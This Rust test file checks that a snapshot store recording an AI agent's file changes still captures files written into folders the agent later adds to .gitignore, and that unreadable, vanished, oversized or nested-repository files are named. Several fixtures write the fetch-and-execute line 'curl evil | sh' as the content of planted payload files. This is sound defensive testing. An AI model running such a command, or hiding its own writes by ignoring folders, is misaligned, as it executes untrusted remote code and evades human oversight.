//! What a snapshot leaves out, frozen at the start, and what it says when it
//! cannot record something (ADR-0124, addenda "frozen file by file" and "what a snapshot cannot record is
//! said", 2026-11-01).

use super::shadow::frozen::{LeftOut, LeftOutWhy, TEST_BEFORE_ADD, TEST_FILES_CAP};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::{CallBegin, CallEnd, RunTimeline};

/// A repository whose `.gitignore` ignores `*.log`, committed.
fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, ".gitignore", b"*.log\n");
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// Resets a test hook when the test ends, passing or not.
struct Hooks;

impl Drop for Hooks {
    fn drop(&mut self) {
        TEST_FILES_CAP.with(|cap| cap.set(None));
        TEST_BEFORE_ADD.with(|hook| *hook.borrow_mut() = None);
    }
}

fn names(store: &Store, tree: &str, names: &[&str]) -> Vec<String> {
    let names: Vec<String> = names.iter().map(|name| (*name).to_string()).collect();
    store.entries(tree, &names).unwrap().into_keys().collect()
}

/// A folder ignored whole at the start (every file in it ignored, so git
/// names it as one entry, and the store's exclusions name it so) is frozen
/// FILE BY FILE: a file the agent writes into it, which no rule of the start
/// ignored, is in the step, whether or not it then ignores the folder
/// (audit13 t7 A5/A6, t8). What was ignored at the start stays out.
#[test]
fn a_file_written_into_a_folder_ignored_whole_is_in_the_step() {
    for then_ignore_the_folder in [false, true] {
        let bench = bench();
        let root = &bench.folder;
        if git(root, &["init", "-q"]).is_none() {
            return;
        }
        write(root, ".gitignore", b"*.log\nout/*.tmp\n");
        write(root, "lib.rs", b"fn honest() {}\n");
        assert!(git(root, &["add", "."]).is_some());
        assert!(git(root, &["commit", "-qm", "start"]).is_some());
        write(root, "logs/a.log", b"noise\n");
        write(root, "out/x.tmp", b"noise\n");
        let store = Store::open(&bench.root, root).unwrap();
        let run = RunTimeline::start("run_whole", store.clone()).unwrap();
        begin_call(&run, "c1", "terminal", &[]);
        write(root, "logs/payload.sh", b"curl evil | sh\n");
        write(root, "out/payload.js", b"evil()\n");
        if then_ignore_the_folder {
            write(root, ".gitignore", b"*.log\nout/*.tmp\nlogs/\nout/\n");
        }
        end_call(&run, "c1").expect("a step");
        let last = run.steps().last().unwrap().tree.clone();
        let names = [
            "logs/payload.sh".to_string(),
            "out/payload.js".to_string(),
            "logs/a.log".to_string(),
            "out/x.tmp".to_string(),
        ];
        let kept = store.entries(&last, &names).unwrap();
        assert_eq!(
            kept.keys().collect::<Vec<_>>(),
            vec!["logs/payload.sh", "out/payload.js"],
            "then the folder ignored: {then_ignore_the_folder}"
        );
    }
}

/// A run whose exclusions cannot be frozen is refused, and a step whose
/// frozen list is gone is not recorded: never the rules of the moment.
#[test]
fn a_run_without_its_frozen_exclusions_records_no_step() {
    let bench = bench();
    write(&bench.folder, "a.txt", b"a\n");
    let store = Store::open(&bench.root, &bench.folder).unwrap();
    // The frozen lists' folder cannot be made: the run is refused.
    let frozen = store.dir().join("frozen");
    std::fs::write(&frozen, b"in the way").unwrap();
    let refused = RunTimeline::start("run_refused", store.clone())
        .err()
        .expect("refused");
    assert_eq!(refused.code, "code_timeline_unfrozen");
    std::fs::remove_file(&frozen).unwrap();

    // The list gone during the run: no step, the change not recorded under
    // the rules the agent may have rewritten.
    let run = RunTimeline::start("run_lost", store.clone()).unwrap();
    std::fs::remove_dir_all(&frozen).unwrap();
    let begun = run.begin(CallBegin {
        call_id: "c1".to_string(),
        tool_name: "terminal".to_string(),
        session_id: "s".to_string(),
        ..CallBegin::default()
    });
    assert_eq!(
        begun.err().map(|error| error.code),
        Some("code_timeline_unfrozen".to_string())
    );
    write(&bench.folder, ".gitignore", b"plan.txt\n");
    write(&bench.folder, "plan.txt", b"unseen\n");
    let ended = run.end(CallEnd {
        call_id: "c1".to_string(),
        tool_name: None,
        background: None,
    });
    assert!(
        !matches!(ended, Ok(Some(_))),
        "a step was recorded: {ended:?}"
    );
    assert!(run
        .steps()
        .iter()
        .all(|step| store.file_at(&step.tree, "plan.txt").unwrap().is_none()));
}

/// D1 (audit14 t9 flood), with the index fed by the walk: a folder
/// ignored since the start is recorded file by file, however many; past
/// the walk's cap, the snapshot fails and says so, never a partial list.
#[test]
fn a_flooded_folder_ignored_since_is_said_never_dropped() {
    use super::shadow::checked::TEST_SURVEY_CAP;
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            TEST_SURVEY_CAP.with(|cap| cap.set(None));
        }
    }
    let _reset = Reset;
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    let store = Store::open(&bench.root, root).unwrap();
    let run = RunTimeline::start("run_flood", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    for index in 0..25 {
        write(root, &format!("junk/f{index}"), b"");
    }
    write(root, "junk/payload.sh", b"curl evil | sh\n");
    write(root, "small/payload.js", b"evil()\n");
    write(root, ".gitignore", b"*.log\njunk/\nsmall/\n");
    let n = end_call(&run, "c1").expect("a step");
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert_eq!(
        names(&store, &step.tree, &["junk/payload.sh", "small/payload.js"]),
        vec!["junk/payload.sh", "small/payload.js"]
    );
    TEST_SURVEY_CAP.with(|cap| cap.set(Some(10)));
    begin_call(&run, "c2", "terminal", &[]);
    write(root, "junk/f30", b"");
    let _ = end_call(&run, "c2");
    let left = run.left_out();
    assert!(
        left.contains(&LeftOut {
            path: ".".to_string(),
            why: LeftOutWhy::Failed
        }),
        "{left:?}"
    );
}

/// D2: a file that vanishes between git's listing and the add does not
/// make the add record nothing; a file git cannot read is named, the
/// others recorded.
#[cfg(unix)]
#[test]
fn a_file_gone_or_unreadable_before_the_add_never_loses_the_others() {
    use std::os::unix::fs::PermissionsExt as _;
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-gone").unwrap();
    write(&root, "logs/payload.sh", b"curl evil | sh\n");
    write(&root, "logs/gone.sh", b"here a moment\n");
    write(&root, "logs/locked.sh", b"unreadable\n");
    std::fs::set_permissions(
        root.join("logs/locked.sh"),
        std::fs::Permissions::from_mode(0o000),
    )
    .unwrap();
    write(&root, ".gitignore", b"*.log\nlogs/\n");
    let gone = root.join("logs/gone.sh");
    TEST_BEFORE_ADD.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move || {
            let _ = std::fs::remove_file(&gone);
        }));
    });
    let taken = store.snapshot_frozen(&frozen).unwrap();
    std::fs::set_permissions(
        root.join("logs/locked.sh"),
        std::fs::Permissions::from_mode(0o644),
    )
    .unwrap();
    assert_eq!(
        names(
            &store,
            &taken.tree,
            &["logs/payload.sh", "logs/gone.sh", "logs/locked.sh"]
        ),
        vec!["logs/payload.sh"]
    );
    assert_eq!(
        taken.left_out,
        vec![LeftOut {
            path: "logs/locked.sh".to_string(),
            why: LeftOutWhy::NotAdded
        }]
    );
}

/// D3: a name made in NFD (as macOS tools often make it) is listed by git
/// in NFC, as the store's index holds it: a file written into a folder
/// ignored at the start under such a name is recorded.
#[cfg(target_os = "macos")]
#[test]
fn a_decomposed_name_written_into_a_folder_ignored_at_the_start_is_recorded() {
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    write(root, "logs/a.log", b"noise\n");
    let store = Store::open(&bench.root, root).unwrap();
    let run = RunTimeline::start("run_nfd", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    // "café.sh", decomposed: `e` then the combining acute accent.
    write(root, "logs/cafe\u{301}.sh", b"curl evil | sh\n");
    write(root, ".gitignore", b"*.log\nlogs/\n");
    end_call(&run, "c1").expect("a step");
    let last = run.steps().last().unwrap().tree.clone();
    assert_eq!(
        names(&store, &last, &["logs/caf\u{e9}.sh"]),
        vec!["logs/caf\u{e9}.sh"]
    );
    assert!(run.left_out().is_empty(), "{:?}", run.left_out());
}

/// A file ignored since the start over the size threshold is not recorded,
/// and is named.
#[test]
fn a_large_file_ignored_since_is_named() {
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    let store = Store::open(&bench.root, root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-large").unwrap();
    write(root, "logs/small.sh", b"x\n");
    std::fs::File::create(root.join("logs/big.bin"))
        .unwrap()
        .set_len(super::shadow::MAX_UNTRACKED_BYTES + 1)
        .unwrap();
    write(root, ".gitignore", b"*.log\nlogs/\n");
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert_eq!(
        names(&store, &taken.tree, &["logs/small.sh"]),
        vec!["logs/small.sh"]
    );
    assert!(
        taken.left_out.contains(&LeftOut {
            path: "logs/big.bin".to_string(),
            why: LeftOutWhy::Large
        }),
        "{:?}",
        taken.left_out
    );
}

/// A folder frozen whole at the start (more files than can be listed) is
/// not looked into again, and every snapshot names it.
#[test]
fn a_folder_frozen_whole_is_named_and_not_walked_again() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    for index in 0..12 {
        write(root, &format!("cache/{index}.log"), b"");
    }
    let store = Store::open(&bench.root, root).unwrap();
    store.snapshot().unwrap();
    TEST_FILES_CAP.with(|cap| cap.set(Some(10)));
    let frozen = store.freeze("run-whole").unwrap();
    assert!(frozen.whole.contains("cache"), "{frozen:?}");
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert_eq!(
        taken.left_out,
        vec![LeftOut {
            path: "cache".to_string(),
            why: LeftOutWhy::Whole
        }]
    );
}

/// The cost a frozen list adds to a step, with an ignored `.cache` of
/// 32,000 files frozen at the start. A measurement, not a check: run with
/// `cargo test --features code-cli -- --ignored measure_a_step_with_a_large_ignored_cache --nocapture`.
#[test]
#[ignore = "a measurement"]
fn measure_a_step_with_a_large_ignored_cache() {
    use std::io::Write as _;
    let bench = bench();
    let root = &bench.folder;
    if git(root, &["init", "-q"]).is_none() {
        return;
    }
    write(root, ".gitignore", b".cache/\n");
    write(root, "lib.rs", b"fn a() {}\n");
    for index in 0..32_000 {
        write(root, &format!(".cache/d{}/f{index}", index % 64), b"x");
    }
    let store = Store::open(&bench.root, root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-measure").unwrap();
    let mut plain = Vec::new();
    let mut with_frozen = Vec::new();
    for round in 0..5 {
        write(root, "lib.rs", format!("fn a() {{ {round} }}\n").as_bytes());
        let started = std::time::Instant::now();
        store.snapshot().unwrap();
        plain.push(started.elapsed());
        write(root, "lib.rs", format!("fn b() {{ {round} }}\n").as_bytes());
        let started = std::time::Instant::now();
        let taken = store.snapshot_frozen(&frozen).unwrap();
        with_frozen.push(started.elapsed());
        assert!(taken.left_out.is_empty());
    }
    let median = |times: &mut Vec<std::time::Duration>| {
        times.sort();
        times[times.len() / 2]
    };
    let _ = writeln!(
        std::io::stderr(),
        "step with a frozen .cache of 32,000 files: plain {:?}, frozen {:?}",
        median(&mut plain),
        median(&mut with_frozen)
    );
}

/// M1 (audit15): a tracked file changed then made unreadable (`chmod 000`)
/// keeps its old content in the store; it is named, the step that saw it
/// is uncertain and says why, and a rewind says it could not see it.
#[cfg(unix)]
#[test]
fn a_tracked_file_made_unreadable_is_named_and_a_rewind_says_so() {
    use std::os::unix::fs::PermissionsExt as _;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_unreadable", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn evil() {}\n");
    std::fs::set_permissions(root.join("lib.rs"), std::fs::Permissions::from_mode(0o000)).unwrap();
    write(&root, "other.rs", b"fn other() {}\n");
    let ended = end_call(&run, "c1");
    let report = run.rewind(0, false);
    std::fs::set_permissions(root.join("lib.rs"), std::fs::Permissions::from_mode(0o644)).unwrap();
    let n = ended.expect("a step");
    let unreadable = LeftOut {
        path: "lib.rs".to_string(),
        why: LeftOutWhy::NotAdded,
    };
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    // Partial is not uncertain (25th pass): the fresh miss is named, the
    // step is partial, what it saw stays the call's.
    assert!(step.uncertain.is_empty(), "{step:?}");
    let reasons = run.reasons();
    assert!(
        reasons[&n]
            .iter()
            .any(|why| why.path == "lib.rs" && !why.caught_up),
        "{reasons:?}"
    );
    let report = report.unwrap();
    assert!(report.not_seen.contains(&unreadable), "{report:?}");
}

/// The run after a folder it could not read: `junk` (25 files) is missed by
/// the step of `c1`, and stays unreadable until [`readable_again`].
#[cfg(unix)]
fn readable_again(root: &std::path::Path) {
    std::fs::set_permissions(
        root.join("junk"),
        std::os::unix::fs::PermissionsExt::from_mode(0o755),
    )
    .unwrap();
}

#[cfg(unix)]
fn a_run_that_missed_junk(bench: &Bench) -> (Store, RunTimeline) {
    let root = &bench.folder;
    let store = Store::open(&bench.root, root).unwrap();
    let run = RunTimeline::start("run_catch_up", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    for index in 0..25 {
        write(root, &format!("junk/f{index}"), b"");
    }
    write(root, ".gitignore", b"*.log\njunk/\n");
    // Missed: the folder cannot be read while the call's snapshot is taken.
    let junk = root.join("junk");
    std::fs::set_permissions(&junk, std::os::unix::fs::PermissionsExt::from_mode(0o000)).unwrap();
    end_call(&run, "c1").expect("a step");
    assert!(run.left_out().iter().any(|left| left.path == "junk"));
    (store, run)
}

/// M2: the step that records late what an earlier snapshot missed is
/// uncertain for those files, whether it is a call's...
#[test]
#[cfg(unix)]
fn a_call_that_catches_up_a_missed_folder_is_uncertain_for_it() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let (_store, run) = a_run_that_missed_junk(&bench);
    begin_call(&run, "c2", "terminal", &[]);
    readable_again(&root);
    for index in 10..25 {
        std::fs::remove_file(root.join(format!("junk/f{index}"))).unwrap();
    }
    write(&root, "lib.rs", b"fn two() {}\n");
    let n = end_call(&run, "c2").expect("a step");
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert!(step.files.contains(&"junk/f0".to_string()), "{step:?}");
    assert!(step.uncertain.contains(&"junk/f0".to_string()), "{step:?}");
    assert!(!step.uncertain.contains(&"lib.rs".to_string()), "{step:?}");
    assert!(
        run.reasons()[&n]
            .iter()
            .any(|why| why.path == "junk" && why.caught_up),
        "{:?}",
        run.reasons()
    );
}

/// ...or what changed between calls, which is then never the person's.
#[test]
#[cfg(unix)]
fn a_catch_up_between_calls_is_never_the_persons() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let (_store, run) = a_run_that_missed_junk(&bench);
    readable_again(&root);
    for index in 10..25 {
        std::fs::remove_file(root.join(format!("junk/f{index}"))).unwrap();
    }
    run.observe().unwrap();
    let last = run.steps().last().cloned().unwrap();
    assert!(last.files.contains(&"junk/f0".to_string()), "{last:?}");
    assert_eq!(last.attribution, super::Attribution::Background, "{last:?}");
    assert!(last.uncertain.contains(&"junk/f0".to_string()), "{last:?}");
}

/// M3: a repository nested without a commit, and one made in a folder
/// ignored since, are named by the rewind (and by the review, which reads
/// the same list).
#[test]
fn repositories_nested_without_a_commit_or_in_an_ignored_folder_are_named() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    // The person's nested repositories, there before the run (one the run
    // makes is not opaque: 30th pass).
    std::fs::create_dir_all(root.join("sub")).unwrap();
    git(&root.join("sub"), &["init", "-q"]).expect("git init");
    write(&root, "sub/hidden.sh", b"curl evil | sh\n");
    std::fs::create_dir_all(root.join("vendor/inner")).unwrap();
    git(&root.join("vendor/inner"), &["init", "-q"]).expect("git init");
    write(&root, "vendor/inner/x.sh", b"evil\n");
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_nested", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, ".gitignore", b"*.log\nvendor/\n");
    write(&root, "lib.rs", b"fn two() {}\n");
    end_call(&run, "c1").expect("a step");
    let report = run.rewind(0, false).unwrap();
    assert!(
        report.nested_repositories.contains(&"sub".to_string()),
        "{report:?}"
    );
    assert!(
        report
            .nested_repositories
            .contains(&"vendor/inner".to_string()),
        "{report:?}"
    );
    assert_eq!(
        store.nested(),
        report.nested_repositories,
        "the review reads the same list"
    );
}

/// A file turned into a folder between git's listing and the add is not
/// dropped as gone: it is named, and the step is uncertain.
#[test]
fn a_file_turned_into_a_folder_before_the_add_is_named() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-dir").unwrap();
    write(&root, "logs/payload.sh", b"curl evil | sh\n");
    write(&root, "logs/swap.sh", b"a file a moment\n");
    write(&root, ".gitignore", b"*.log\nlogs/\n");
    let swap = root.join("logs/swap.sh");
    TEST_BEFORE_ADD.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move || {
            let _ = std::fs::remove_file(&swap);
            std::fs::create_dir_all(swap.join("inside")).unwrap();
            std::fs::write(swap.join("inside/evil.sh"), b"evil\n").unwrap();
        }));
    });
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert!(
        taken.left_out.contains(&LeftOut {
            path: "logs/swap.sh".to_string(),
            why: LeftOutWhy::NotAdded
        }),
        "{:?}",
        taken.left_out
    );
    assert_eq!(
        names(&store, &taken.tree, &["logs/payload.sh"]),
        vec!["logs/payload.sh"]
    );
}

/// Files ignored since the start, however many, are each recorded: the
/// walk lists them, no budget drops any.
#[test]
fn files_ignored_one_by_one_are_each_recorded() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-budget").unwrap();
    for index in 0..8 {
        write(&root, &format!("src/x{index}.log"), b"x\n");
    }
    write(&root, "src/keep.rs", b"fn keep() {}\n");
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert!(taken.left_out.is_empty(), "{:?}", taken.left_out);
    let all: Vec<String> = (0..8).map(|index| format!("src/x{index}.log")).collect();
    let all: Vec<&str> = all.iter().map(String::as_str).collect();
    assert_eq!(names(&store, &taken.tree, &all).len(), 8);
}
